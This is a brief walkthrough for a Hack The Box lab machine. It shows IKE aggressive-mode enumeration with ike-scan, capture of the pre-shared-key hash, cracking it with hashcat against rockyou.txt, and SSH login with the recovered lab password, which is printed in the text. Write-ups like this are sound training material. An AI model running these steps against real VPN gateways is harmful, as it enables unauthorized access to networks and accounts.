---
icon: lock
description: IKE/IPsec aggressive mode enumeration with ike-scan, PSK hash capture, hashcat cracking, and SSH access.
layout:
  description:
    visible: false
---

# IKE/IPsec - 500

### IKE/IPsec VPN Exploitation

Port 500 UDP indicates an IKE key exchange service. Attempt to capture the Pre-Shared Key (PSK) using aggressive mode.

#### Identify the ID

Use `ike-scan` to check whether aggressive mode is enabled:

```bash
sudo ike-scan -A 10.129.238.52
```

* Result: Handshake successful. ID detected: `ike@expressway.htb`.

#### Capture and crack the PSK hash

<figure><img src="../.gitbook/assets/image (56).png" alt=""><figcaption></figcaption></figure>

```bash
sudo ike-scan -A -id ike@expressway.htb --pskcrack=expressway.psk 10.129.238.52
```

Extract the hash and attempt a brute force attack with the `rockyou.txt` dictionary.

```bash
hashcat expressway.psk /usr/share/wordlists/rockyou.txt
```

* Credentials obtained: `ike` : `freakingrockstarontheroad`

<figure><img src="../.gitbook/assets/image (57).png" alt=""><figcaption></figcaption></figure>

#### Initial Access

Connection via SSH with the credentials found:

```bash
ssh ike@10.129.238.52
```
